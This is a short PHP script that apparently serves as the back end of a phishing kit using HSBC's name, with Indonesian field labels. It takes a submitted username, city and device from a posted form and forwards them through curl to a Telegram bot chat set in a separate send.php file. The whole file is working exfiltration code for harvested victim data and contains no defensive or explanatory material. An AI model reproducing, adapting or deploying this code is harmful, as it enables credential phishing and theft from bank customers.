<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();
include "./send.php";
$data = json_decode(file_get_contents("php://input"), true);

if ($data) {
    $message = "꧁•⊹٭𝑭𝒐𝒓𝒎 𝑯𝑺𝑩𝑪٭⊹•꧂\n\n";
    $message .= "Username: " . $data['username'] . "\n\n";
    $message .= "Kota: " . $data['city'] . "\n";
    
    $message .= "Perangkat: " . $data['device'] . "\n";


    $url = "https://api.telegram.org/bot$id_bot/sendMessage";
    $send = [
        'chat_id' => $telegram_id,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $send);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);
}
?>